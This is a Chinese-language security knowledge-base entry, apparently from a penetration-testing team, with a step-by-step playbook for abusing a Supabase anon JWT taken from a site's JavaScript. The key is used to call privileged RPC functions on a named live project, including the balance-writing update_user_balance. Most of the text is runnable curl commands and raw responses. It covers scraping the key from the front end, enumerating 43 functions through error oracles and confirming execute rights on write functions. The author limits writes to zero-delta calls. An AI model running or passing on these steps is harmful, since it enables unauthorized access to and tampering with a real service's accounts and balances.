# 24sub 前端 anon JWT → 共用 Supabase 项目 RPC 函数级 EXECUTE 漏配（含写函数 update_user_balance 零净实证）

## 0. 一句话结论

前端 JS chunk 硬编码的 Supabase anon JWT（payload `role=anon`）指向项目 `gmnlzlvbrzdymemmmjpy`。该项目 public schema 的 SECURITY DEFINER 函数**未对 anon 做 REVOKE**，零账号零 Cookie 即可：

- `POST /rest/v1/rpc/generate_referral_code` → **200**，返回全新邀请码 `"REF5A696C"`（再次调用得到不同新码 ⇒ 函数真实运行，可无限生成）
- `POST /rest/v1/rpc/get_cdk_stats` → **200**，`[]`
- `POST /rest/v1/rpc/update_user_balance` → **200**（写语义函数，用 `delta=0` 零净试执行；三值 user_id 全部 200）：

```http
POST /rest/v1/rpc/update_user_balance      (apikey + Authorization: Bearer <anon>)
{"user_id":0,"delta":0}            → 200 []
{"user_id":1,"delta":0}            → 200 []
{"user_id":2147483647,"delta":0}   → 200 []
```

并用错类型参数逼出 PostgreSQL 错误，证明请求**已进入函数参数绑定**（形参 `user_id integer`、`delta numeric`），排除「PostgREST 空路由放行」：

```text
{"user_id":0,"delta":"zzz_not_int"}   → 400 {"code":"22P02","message":"invalid input syntax for type numeric: \"zzz_not_int\""}
{"user_id":99999999999,"delta":0}     → 400 {"code":"22003","message":"value \"99999999999\" is out of range for type integer"}
```

- 阴性对照 `POST /rest/v1/rpc/expire_grok_reservations` → **401 `42501` permission denied for function**（属逐函数漏配，不是整 schema 放行）

> **去重说明 / 关联**：同一 Supabase 项目的 anon RPC 完整打法、PGRST202 签名 oracle 与 42703 列名 oracle 见 **kb#27291**（其步骤 1 已记录 `update_user_balance {"delta":1,"user_id":1}` → 200 `[]`，但那是**非零净写尝试**，不宜复用）；本条 = 24sub 侧入口 + 43 函数清册 + **写语义函数的零净 EXECUTE 判据（delta=0 + 类型错误 oracle）与行级不可证的根因**。
> 复用价值：同一项目 ref 被多个前台品牌共用 —— 任一前台 bundle 泄一次 anon JWT，等于整套共用后端的 RPC 面全部可达。

## 1. 前置条件

- 目标前端可达；从首页/登录页引用的 JS chunk **现取** anon JWT（随构建轮换，勿抄历史值）：

```bash
curl -sS --noproxy '*' "https://<target>/" -o idx.html
grep -oE '/assets/[^"]+\.js|/static/[^"]+\.js' idx.html | sort -u | head
curl -sS --noproxy '*' "https://<target><chunk>" -o app.js
grep -oE 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9[A-Za-z0-9._-]+' app.js | sort -u
# 解 payload：base64url 中段应含 {"iss":"supabase","ref":"<REF>","role":"anon","exp":<远期>}
```

- **必须直连**：`curl --noproxy '*'`（python 用 `urllib` + `ProxyHandler({})`）。经企业/平台 mitm 代理会 TLS `unexpected eof`，是本类目标最常见的假阴性来源。
- `apikey` 与 `Authorization: Bearer` **两个头同时**带 anon JWT，`Content-Type: application/json`。
- 串行 ≥2s。

```bash
ANON='<现取的 anon JWT>'
AH=(-H "apikey: $ANON" -H "Authorization: Bearer $ANON" -H 'Content-Type: application/json')
SB=https://<REF>.supabase.co
```

本实例：`<REF> = gmnlzlvbrzdymemmmjpy`，入口 `https://gmnlzlvbrzdymemmmjpy.supabase.co/rest/v1/rpc/...`

## 2. 三段判据（缺一不可）

### A. 阳性：anon 对 SECURITY DEFINER 函数有 EXECUTE，且有可观测副作用

```bash
curl -sS --noproxy '*' -X POST "$SB/rest/v1/rpc/generate_referral_code" "${AH[@]}" -d '{}' -w '\n[%{http_code}]\n'
```

实测回显：

```text
"REF5A696C"
[200]
```

再调一次应得到**不同的新码**（历史同类实例两次分别 `REF2D5DD4` / `REF845C3F`）——值每次不同 = 函数真实执行、可无限生成，不是空放行。

### B. 第二个函数复证（排除单函数偶发误配）

```bash
curl -sS --noproxy '*' -X POST "$SB/rest/v1/rpc/get_cdk_stats" "${AH[@]}" -d '{}' -w '\n[%{http_code}]\n'
# → [] [200]
```

### C. 阴性对照（不可省：排除「整个 schema 一律放行」）

```bash
curl -sS --noproxy '*' -X POST "$SB/rest/v1/rpc/expire_grok_reservations" "${AH[@]}" -d '{}' -w '\n[%{http_code}]\n'
# → {"code":"42501","message":"permission denied for function expire_grok_reservations"} [401]
```

**判读表**

| A/B 观察 | C 观察 | 结论 |
|---|---|---|
| 200 + 新邀请码/真实返回 | 401 `42501` | 函数级 EXECUTE 漏配成立（逐函数 ACL 存在，仅部分函数漏配） |
| 200 `[]` 且无可观测副作用 | 401 `42501` | 只能判「有 EXECUTE」，不能宣称写入生效——需按第 4 节零净判据加固，或真实 user_id 复测 |
| 401 `42501` | — | 该函数已 REVOKE，漏洞不成立 |
| 404 `PGRST202` | — | 函数名或签名不匹配（有参函数用 `{}` 调也会 404），不是权限结论 |

## 3. 函数清册：PGRST202 存在性 oracle

```bash
curl -sS --noproxy '*' -X POST "$SB/rest/v1/rpc/update_zz_probe" "${AH[@]}" -d '{}'
```

```json
{"code":"PGRST202","hint":"Perhaps you meant to call the function public.update_user_balance",
 "message":"Could not find the function public.update_zz_probe without parameters in the schema cache"}
```

按前缀批量扫描（`update_/create_/get_/set_/add_/release_/record_/complete_/process_/hold_/claim_/expire_/generate_/reserve_/confirm_/refund_/...`），本次收敛出 **43 个真实函数名**，写语义高危候选：

```text
update_user_balance            update_card_balance
set_card_payment_enabled       set_plus_recharge_route
create_grok_order              claim_gpt365_pro20
release_grok_card              record_grok_payment
complete_pro500_manual_order   process_bidirectional_reward
hold_card_payment_risk         generate_referral_code
get_cdk_stats                  expire_grok_reservations
...（共 43 个）
```

> 「存在」≠「anon 有权执行」。每个候选都要单独做 A/B/C 三态判定，200 才算漏配。

## 4. update_user_balance 的零净 EXECUTE 判据（本次增量，最可复用的一段）

### 4.1 设计原则

写语义函数（SECURITY DEFINER 直接改余额）**不能**照 `{"delta":1,"user_id":1}` 去打 —— 那是在改一个不知属主的账号。但只发只读函数又证明不了写函数的权限。两个正交手段解决矛盾：

1. **零净**：`delta=0`，无论命中哪一行余额净变化都为 0；`user_id` 取 `0` / `1` / `2147483647` 这类**必不存在或极不可能有人**的值。
2. **类型 oracle**：故意投错类型，让 PostgreSQL 在**参数绑定阶段**报错（`22P02` invalid input syntax for type numeric / `22003` out of range for type integer）。能拿到这两个错误码，就证明请求真的被解析成对**具体函数**的调用、形参类型已确定，从而排除「PostgREST 对空路由 / jsonb 单参兜底返回 200」的假阳性。

### 4.2 请求序列（串行 ≥2s，零 Cookie，只带 anon JWT）

```http
0) GET /auth/v1/settings                         → 200（609B，anon JWT 有效，鉴权前提成立）

1) POST /rest/v1/rpc/update_user_balance
   {"user_id":0,"delta":0}                       → 200 []     ← 核心判据：EXECUTE 存在
2) {"user_id":1,"delta":0}                       → 200 []     ← 顺序变体
3) {"user_id":2147483647,"delta":0}              → 200 []     ← 上界值，排除单值偶然

4) {"user_id":0,"delta":"zzz_not_int"}           → 400 22P02  ← delta 形参 = numeric
5) {"user_id":99999999999,"delta":0}             → 400 22003  ← user_id 形参 = integer（4 字节）

6) POST /rest/v1/rpc/expire_grok_reservations {}  → 401 42501  ← 阴性对照
```

全部只带：

```http
apikey: <anon JWT>
Authorization: Bearer <anon JWT>
Content-Type: application/json
```

### 4.3 判读表

| 观察 | 结论 |
|---|---|
| 200 `[]` + 错类型 400 `22P02`/`22003` + 同项目 42501 负控 | **函数级 EXECUTE 漏配成立**，且形参名与类型已实证 |
| 200 `[]` 但错类型也 200 | 可能整体兜底/空路由，不能下结论 |
| 401 `42501` | 该函数已 REVOKE |
| 404 `PGRST202` | 函数不存在或形参名不匹配（`details`/`hint` 可能泄真实签名） |
| **400 `22P02` / `22003`** | **不是失败**，是「已进入 PG 参数绑定」的正证据 |

### 4.4 为什么只能证到函数级：行级不可证的根因（重要，别在这上面烧包）

想把「+1 / -1 回滚」做成行级自证，必须先有一个**已知存在且属于自己**的整数 user_id，本实例两条路都断了：

1. **自有账号不是 Supabase Auth 用户** —— `POST /auth/v1/token?grant_type=password`（自有前台账号凭据）→ `400 {"error_code":"invalid_credentials"}`，拿不到带 `sub` 的 Supabase JWT，也就没有「自己的」Supabase 用户身份。
2. **RLS 全过滤读不到自有行** —— `GET /rest/v1/users?select=id,email,balance&email=eq.<own>` 带 anon → `200 []` + `content-range: */0`。列 `id/balance` 存在（可用 42703 oracle 验证），但行对 anon 不可见，无法把前台 UUID 身份映射成整数 user_id。

⇒ 对任何**猜测的整数 user_id** 发 `+1/-1` 都属于篡改他人余额，越红线。此时正确做法就是停在「函数级 EXECUTE + 参数绑定」的证据强度，并在报告里写清「行级写效果未验证」，**不要**为了凑证据去猜 id 打增量。

## 5. 负结论：未知名函数的形参名不可得（省时间）

对 43 个函数各投一次 `{"zz_probe_param_name_xyz": null}`：**全部 404 PGRST202，且 details/hint 只回显我传入的假键名，不回吐真实形参列表**。

⇒ 本项目**不能**用「错形参名」逼出**未知**函数的真实签名。例外：`update_user_balance(delta, user_id)` 的签名此前已由 kb#27291 的 oracle 得到，故本次可直接补参实调；其余写语义函数无法在不违反只读红线的前提下补参，只能停在「存在性 + 权限待证」。不要在这条路上反复烧包。

## 6. 常见失败原因

1. `curl: (35) TLS unexpected eof` / `000`：走了代理 —— 加 `--noproxy '*'`，或 python `ProxyHandler({})`。
2. `401 42501`：该函数已 REVOKE（正常对照），或 anon JWT 已过期/取错 —— 解 payload 看 `role` / `ref` / `exp`；先打 `/auth/v1/settings` 确认 key 有效。
3. `404 PGRST202`：函数不存在，或存在但需要带参；`{}` 调有参函数同样 404。
4. `400 22P02 / 22003`：**这是好现象**，说明参数绑定生效、形参类型已确定；不要当成请求失败而放弃。
5. `200` 但空 `[]`：只说明 EXECUTE 放行，不等于行级写入生效；必须找到可观测副作用（新码 / 新行 / 变更后的余额）或按第 4 节补齐类型实证才能升级结论。
6. 只带 `apikey` 不带 `Authorization`：部分实例回 401，按本文双头写法。
7. 表级 GET 200 ≠ 可读数据：必须带 `Prefer: count=exact` + `Range: 0-0` 看 `content-range`，`*/0` 表示 RLS 全过滤。

## 7. 本次边界（不超卖）

- `update_user_balance` 仅以 `delta=0` 调用；**未**对任何 user_id 发非零 delta，未观测/未宣称行级余额变更。
- 未取得 service_role 密钥，未读取任何用户 / 订单 / 兑换凭证数据（`users` 表对 anon 为 `*/0`）。
- `generate_referral_code` 的副作用是生成新邀请码（可无限生成），未验证其是否落库并归属某用户。
- 证据为直连 python urllib 原始请求/响应（未走代理、未采到该函数的代理流量快照），可按第 2、4 节逐条重放。
- 关联条目：kb#27291（同项目 anon RPC 完整打法 + 42703 列名 oracle）、kb#27442（RPC EXECUTE 归属的零执行判据）。